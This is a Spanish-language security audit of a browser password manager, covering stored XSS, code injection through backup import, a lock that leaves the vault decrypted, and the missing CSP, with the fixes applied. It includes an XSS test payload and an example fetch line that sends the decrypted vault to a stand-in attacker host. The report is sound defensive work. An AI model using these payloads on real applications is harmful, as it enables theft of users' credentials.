# Auditoría de seguridad — OBSIDIAN Password Manager

> Escrita cuando todo estaba en `index.html`. Hoy el código está en `js/`, así que las referencias a líneas son históricas.

**Fecha:** 24 de julio de 2026
**Alcance:** `index.html`, `sw.js`, `manifest.json`, `icon.svg`, `terminal-site.html`, `README.md`
**Metodología:** revisión manual de código (SAST), modelado de amenazas, y pruebas funcionales sobre las correcciones.

---

## Primero: "se ve todo el código con inspeccionar elemento"

Esto **no es una vulnerabilidad y no tiene arreglo** — conviene sacárselo de la cabeza antes de seguir.

Cualquier app web entrega su HTML, CSS y JS al navegador del usuario para poder ejecutarse. No hay forma de ocultarlo: minificar u ofuscar solo agrega una molestia de treinta segundos para cualquiera con un formateador. Todo lo que llegue al cliente es público, por definición.

Los gestores de contraseñas serios (Bitwarden, KeePassXC, 1Password) publican su código a propósito. La seguridad no viene de esconder el algoritmo, viene de que **el algoritmo aguante aunque el atacante lo conozca entero** — es el principio de Kerckhoffs, de 1883.

La pregunta correcta no es "¿pueden ver mi código?" sino **"¿el código revela algún secreto?"**. Escaneé los cuatro archivos buscando claves de API, tokens, credenciales y endpoints privados: **no hay ninguno**. Ese aspecto está bien.

Lo que sí encontré son otras trece cosas, y varias son serias.

---

## Resumen ejecutivo

| Severidad | Hallazgos | Estado |
|---|---|---|
| Crítico | 3 | Corregidos |
| Alto | 5 | Corregidos |
| Medio | 7 | Corregidos |
| Bajo | 5 | Corregidos |
| Recomendaciones estructurales | 4 | Pendientes (requieren refactor) |

La criptografía de base está **bien elegida**: AES-256-GCM vía Web Crypto API, IV aleatorio de 96 bits por operación, salt de 128 bits, PBKDF2 con SHA-256. No inventaste tu propio cifrado, que es el error que hunde al 90% de los proyectos de este tipo.

El problema no está en el cifrado. Está en que **la capa de presentación podía ser secuestrada**, y una vez secuestrada, el cifrado deja de importar: el atacante lee la bóveda ya descifrada, en memoria, con la clave activa.

---

## Críticos

### C-1 · XSS almacenado en el renderizado de entradas

**Dónde:** `renderList()`, `renderAlerts()`, `renderLog()`, `buildVSW()`, `showHistory()`, y cuatro modales.

Los datos del usuario se interpolaban crudos dentro de `innerHTML`:

```js
<div class="esite">${e.site}</div>
<div class="emeta"><span class="euser">${e.user || '—'}</span>...
```

Si guardás una entrada con el nombre de sitio `<img src=x onerror="...">`, ese código **se ejecuta cada vez que abrís la bóveda**, con la clave maestra activa en memoria y todas las contraseñas descifradas en `entries`. Un atacante que logre insertar una entrada (backup manipulado, extensión maliciosa, alguien con acceso momentáneo a la PC) obtiene la bóveda completa.

En un gestor de contraseñas, esto es el peor escenario posible: XSS con acceso a texto plano.

**Corregido:** función `esc()` aplicada a toda interpolación de datos del usuario en `innerHTML` — sitio, usuario, categoría, URL, notas, nombres de vault, campos del log y los IDs de entrada. Los `onclick` que recibían IDs ahora leen de `data-*` en lugar de concatenar strings.

### C-2 · Inyección de código al importar un archivo `.vault`

**Dónde:** `importBackup()`

```js
fn: `doImportar(${JSON.stringify(JSON.stringify(data))})`
```

El contenido completo del archivo importado se incrustaba dentro de un atributo `onclick="..."`. Como `JSON.stringify` escapa comillas para JavaScript pero **no para HTML**, la primera `"` del payload cerraba el atributo y el resto se parseaba como atributos HTML nuevos.

Consecuencia: **abrir un archivo `.vault` malicioso ejecutaba código arbitrario**, sin siquiera escribir la contraseña. Y "importá este backup" es exactamente el tipo de pedido que la gente acepta sin desconfiar.

**Corregido:** el payload ya no viaja por el DOM. Se guarda en la variable `pendingImport` y el handler la lee directamente. Además se agregó validación estricta antes de tocar nada: `vaults` y `salt` deben ser strings base64 válidos, con límites de tamaño.

### C-3 · Escape inefectivo en la URL de cada entrada

**Dónde:** `renderList()`

```js
const safeUrl = e.url ? (...).replace(/'/g, '&apos;') : '';
`<div class="eurl" onclick="window.open('${safeUrl}','_blank')">`
```

El nombre `safeUrl` es engañoso. Dentro de un atributo HTML, el parser **decodifica las entidades antes** de que el motor de JS vea el string: `&apos;` vuelve a ser `'` y rompe el literal. El escape no protegía nada.

**Corregido:** la URL pasa por `data-url` escapado, y `openUrl()` la valida con el constructor `URL` aceptando únicamente `http:` y `https:` antes de abrirla, con `noopener,noreferrer`.

---

## Altos

### A-1 · Sin Content-Security-Policy ni cabeceras de seguridad

No había CSP, `X-Frame-Options`, `Referrer-Policy` ni `Permissions-Policy`. Sin CSP, un XSS puede exfiltrar la bóveda con un simple `fetch('https://atacante.com', {method:'POST', body: JSON.stringify(vaults)})`. Sin `frame-ancestors`, la app se puede embeber en un iframe para clickjacking.

**Corregido:** CSP restrictiva en `<meta>` más los archivos `vercel.json` y `_headers` para aplicarla como cabecera real. Lo importante acá es `connect-src 'self'` combinado con `img-src 'self' data:` — aunque un XSS llegue a ejecutarse, **no tiene por dónde sacar los datos**. Es la diferencia entre una brecha y un susto.

### A-2 · La bóveda descifrada sobrevivía al bloqueo

**Dónde:** `lockVault()`

```js
function lockVault() { ck = null; entries = []; stopAL(); ... }
```

Se limpiaba `entries` pero **no `vaults`**, que es el objeto que contiene todas las bóvedas descifradas. Tampoco se limpiaba el DOM: las tarjetas renderizadas, el log, los campos del formulario y la contraseña generada seguían ahí. El "bloqueo" era una pantalla encima de datos intactos — accesibles desde la consola con solo escribir `vaults`.

**Corregido:** `lockVault()` ahora descarta `vaults`, `logCache`, `vis`, `lastGen`, `masterTemp`, `pendingImport`, cierra el modal abierto y vacía los contenedores del DOM y los inputs.

### A-3 · Cambio de contraseña maestra sin verificar la actual

`startCambiarMaster()` iba directo a pedir la contraseña nueva. Cualquiera frente a una sesión desbloqueada y desatendida podía re-cifrar la bóveda con una contraseña propia y dejarte afuera de tus propios datos.

Es inconsistente además con el resto de la app: borrar un vault y vaciar la bóveda sí pedían confirmación.

**Corregido:** paso previo obligatorio que verifica la contraseña actual antes de habilitar el cambio.

### A-4 · Registro de actividad en texto plano

El log se guardaba con `JSON.stringify` sin cifrar, y cada entrada incluye el nombre del sitio:

```js
addLog('Contraseña copiada', e.site, ...)
```

Cualquiera con acceso a `localStorage` leía, sin la contraseña maestra, **para qué servicios tenés credenciales y cuándo los usaste**. En qué banco tenés cuenta es información sensible incluso sin la contraseña.

**Corregido:** el log ahora se cifra con la misma clave que la bóveda, con caché en memoria y migración automática de los logs viejos en texto plano.

### A-5 · Cualquier contraseña desbloqueaba si la bóveda estaba vacía

**Dónde:** `unlockMaster()`

```js
const e2 = localStorage.getItem(K.V); if (e2) await adec(k, e2);
ck = k;  // ← si e2 no existía, nunca se verificó nada
```

La verificación dependía de que existiera un blob cifrado. Si `vlt_v6` se borraba o corrompía pero el salt seguía ahí, **cualquier contraseña era aceptada** y la app arrancaba con una bóveda vacía nueva. El mismo patrón estaba en `doEliminarVault()` y `doLimpiarAll()`, donde la "confirmación por contraseña" se volvía decorativa.

**Corregido:** canary cifrado (`vlt_k6`) que permite verificar la clave siempre, independiente del estado de la bóveda. Función `verifyKey()` usada en los cuatro puntos de verificación.

---

## Medios

### M-1 · Desbordamiento de pila con bóvedas grandes — pérdida silenciosa de datos

```js
return btoa(String.fromCharCode(...b));
```

El spread pasa cada byte como argumento separado. Superados ~100 KB de bóveda, esto tira `RangeError: Maximum call stack size exceeded`. Y como `saveVaults()` no captura errores, **el guardado falla en silencio**: seguís usando la app normalmente y al bloquear perdés todo lo agregado.

Lo verifiqué: con 1,2 MB el código original revienta, el corregido procesa sin problema.

**Corregido:** conversión a base64 por bloques de 32 KB. Probado con 4000 entradas (~1,6 MB) con round-trip completo.

### M-2 · PBKDF2 con 310.000 iteraciones, sin versionado

310k era la recomendación de OWASP de 2021. La guía actual para PBKDF2-HMAC-SHA256 es **600.000**. Más grave que el número era la ausencia de versionado: el valor estaba hardcodeado, así que no había forma de subirlo sin dejar afuera a todos los usuarios existentes.

**Corregido:** iteraciones almacenadas en `vlt_i6`. Instalaciones nuevas usan 600k; las existentes se detectan como legacy (310k), desbloquean normalmente y **se migran de forma transparente** al primer unlock exitoso, con salt nuevo y re-cifrado completo.

### M-3 · Sesgo del operador módulo en el generador

```js
p += pool[rnd[i] % pool.length];
```

`2^32` no es divisible por el tamaño del pool, así que los primeros caracteres del pool salen con probabilidad levemente mayor. El sesgo es chico, pero es gratis eliminarlo y en un generador de contraseñas no hay razón para dejarlo.

**Corregido:** muestreo por rechazo, descartando los valores del rango sobrante.

### M-4 · Portapapeles sin auto-borrado

`navigator.clipboard.writeText(e.pass)` dejaba la contraseña disponible indefinidamente. El portapapeles es compartido con todas las apps y pestañas del sistema.

**Corregido:** helper `copyToClip()` que limpia el portapapeles a los 30 segundos y avisa al usuario.

### M-5 · Sin límite de intentos de desbloqueo

Un script podía probar contraseñas sin pausa. PBKDF2 impone un costo natural, pero sumar fricción es trivial.

**Corregido:** backoff exponencial a partir del quinto intento fallido, tope de 5 minutos, contador reseteado al desbloquear.

### M-6 · Service worker cacheaba respuestas de terceros

Cacheaba cualquier respuesta con status 200, incluidas las del CDN, y ante cualquier fallo de red devolvía `'./'` — también para peticiones que no eran de navegación. Un recurso de CDN comprometido quedaba **persistido en el dispositivo** aunque el CDN se arreglara.

**Corregido:** solo mismo origen, solo GET, solo respuestas `basic`, y fallback restringido a navegación.

### M-7 · Dependencias de CDN sin SRI

`bootstrap-icons` y Google Fonts se cargan desde CDN sin atributo `integrity`. Si jsDelivr sirviera CSS manipulado, podría usarse para exfiltrar datos vía selectores de atributo. Además contradice el "100% offline · sin servidores" del README: cada carga expone tu IP a Google y a jsDelivr.

**Corregido parcialmente:** la CSP acota los orígenes permitidos. La solución completa es self-hostear — ver pendientes.

---

## Bajos

- **B-1** · Campo de contraseña de entrada era `type="text"`, visible en pantalla. Ahora es `type="password"` con botón ver/ocultar.
- **B-2** · Campos de contraseña sin `autocomplete` / `spellcheck="false"`. Corregido — evita que el corrector ortográfico envíe texto a servicios de la plataforma.
- **B-3** · Sin bloqueo al ocultar la pestaña. Agregado: bloqueo tras 60 s en segundo plano.
- **B-4** · `window.open` sin `noopener`. Corregido.
- **B-5** · El README afirma "zero trust" y "sin servidores" con dependencias de CDN activas. Conviene ajustar el texto o self-hostear.

`terminal-site.html` es HTML estático sin JavaScript. No presenta riesgo de inyección; solo necesita las mismas cabeceras de seguridad.

---

## Pendientes — requieren refactor, no los apliqué

Estos cuatro son los que más rinden de acá en adelante. Ninguno es urgente para el push de hoy.

**P-1 · Sacar el JS a un archivo externo y eliminar los `onclick` inline.**
Es el más importante. La CSP actual necesita `'unsafe-inline'` porque todo el JS está embebido y los handlers son atributos HTML. Con `'unsafe-inline'`, la CSP **no bloquea la ejecución de XSS** — solo bloquea la exfiltración, que ya es mucho, pero es la mitad del beneficio. Moviendo el JS a `app.js` y reemplazando los `onclick` por `addEventListener`, podés usar `script-src 'self'` y cerrar el vector entero. Es medio día de trabajo mecánico.

**P-2 · Self-hostear los iconos y las fuentes.**
Descargá `bootstrap-icons` y las fuentes al repo. Elimina dos orígenes de la CSP, cierra el riesgo de cadena de suministro, cumple de verdad la promesa offline y mejora el tiempo de carga.

**P-3 · Evaluar Argon2id vía WebAssembly.**
PBKDF2 es lo mejor disponible nativamente en Web Crypto, pero es débil frente a ataques con GPU. Argon2id es resistente a memoria y es el estándar recomendado hoy. `argon2-browser` pesa ~40 KB.

**P-4 · Considerar IndexedDB con `CryptoKey` no extraíble.**
`localStorage` es síncrono, limitado y accesible desde cualquier script del origen. IndexedDB permite guardar objetos `CryptoKey` marcados como no extraíbles, de modo que ni siquiera un XSS puede leer el material de clave.

---

## Archivos entregados

| Archivo | Cambio |
|---|---|
| `index.html` | 40 correcciones aplicadas, comentadas en el código |
| `sw.js` | Reescrito — mismo origen, GET, sin respuestas opacas |
| `vercel.json` | **Nuevo** — cabeceras de seguridad para Vercel |
| `_headers` | **Nuevo** — equivalente para Netlify |
| `AUDITORIA-SEGURIDAD.md` | Este documento |

`manifest.json` e `icon.svg` no requieren cambios.

---

## Verificación antes del push

Corrí estas pruebas sobre el código corregido — las 12 pasan:

- Round-trip AES-GCM con 4000 entradas (~1,6 MB)
- Rechazo de clave incorrecta por la etiqueta GCM
- Canary: verifica con clave correcta, rechaza la incorrecta
- IV distinto en cada cifrado
- `esc()` neutraliza cuatro payloads XSS reales
- Generador: longitud exacta, pool respetado, sin colisiones en 300 corridas
- Validación de import: rechaza payload no-base64, acepta backup legítimo

Sintaxis JS validada con `node --check` en los tres bloques de script.

**Probá a mano antes de pushear, en este orden:**

1. Crear una bóveda nueva → verificar que `localStorage.vlt_i6` diga `600000`
2. Agregar una entrada con el sitio `<img src=x onerror=alert(1)>` → debe mostrarse como texto literal, sin alert
3. Bloquear → abrir consola → escribir `vaults` → debe devolver `{}`
4. Exportar backup → importar → verificar que las entradas vuelvan
5. Cambiar contraseña maestra → debe pedir la actual primero
6. Copiar una contraseña → esperar 30 s → pegar → debe estar vacío
7. Si tenés datos con la versión anterior: desbloquear y confirmar que aparece "Cifrado reforzado" en el log

Si algo falla, tenés los archivos originales para volver atrás.

---

## Una nota final

Ninguno de estos hallazgos indica un mal diseño de fondo. Elegiste bien la criptografía, que es lo difícil de corregir después. Lo que fallaba era la frontera entre datos y código en la capa de presentación — el error más común en apps que renderizan con template strings, y el que más caro se paga justamente en un gestor de contraseñas, donde el atacante que consigue ejecutar JS ya no necesita romper el AES.

Si más adelante querés que esto lo use gente que no seas vos, el paso siguiente es P-1 más una auditoría externa. Un gestor de contraseñas es de las cosas más difíciles de ofrecer a terceros con responsabilidad.
